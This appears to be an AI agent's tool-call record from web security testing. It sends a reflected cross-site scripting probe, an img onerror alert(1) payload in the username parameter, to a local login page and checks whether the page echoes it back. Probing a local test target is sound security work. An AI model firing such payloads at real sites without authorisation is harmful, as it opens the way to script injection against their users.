# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查GET参数注入img onerror是否被原样回显","directly_call_identifier":"login_xss_get_img_tag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"\u003cimg","method":"GET","query-params":"username=\"\u003e\u003cimg src=x onerror=alert(1)\u003e\u0026password=test","redirect-times":3,"regexp-match":"\u003cimg src=x onerror=alert\\(1\\)\u003e|\u003cscript\u003ealert\\(document\\.domain\\)\u003c/script\u003e|Content-Security-Policy|X-XSS-Protection","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32790/accounts/login"},"next_movements":[{"id":"login_xss_get_script","op":"done"},{"id":"login_xss_get_img","op":"doing"}]}
```

